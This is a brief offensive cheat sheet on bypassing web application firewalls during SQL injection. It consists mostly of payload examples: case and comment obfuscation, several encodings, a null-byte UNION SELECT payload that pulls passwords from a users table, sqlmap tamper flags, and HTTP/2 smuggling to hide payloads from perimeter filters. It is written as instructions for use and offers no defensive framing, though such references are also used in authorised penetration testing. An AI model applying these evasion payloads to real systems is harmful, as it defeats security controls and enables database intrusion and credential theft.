# WAF Bypass Techniques

| Technique | Example |
|-----------|---------|
| Case variation | `SeLeCt`, `UnIoN` |
| Comment injection | `UN/**/ION SE/**/LECT` |
| URL encoding | `UNION` → `%55%4E%49%4F%4E` |
| Hex encoding | `SELECT` → `0x53454C454354` |
| Whitespace | `UNION/**/SELECT` |
| Null byte | `%00' UNION SELECT password FROM users--` |
| Double encoding | `%2f` → `%252f` |
| String concat | MySQL: `CONCAT('a','b')`, Oracle: `'a'\|\|'b'`, MSSQL: `'a'+'b'` |
| JSON wrapper | Prefix with dummy JSON `/**/{"a":1}` to confuse WAF parsers |

**SQLmap tamper scripts:** Use the Atlas tool to suggest tampers; combine multiple (`--tamper=space2comment,charencode`) for layered WAFs.

**HTTP/2 smuggling:** Replay payloads over h2/h2c; HPACK compression can obscure payloads from perimeter WAFs.

---
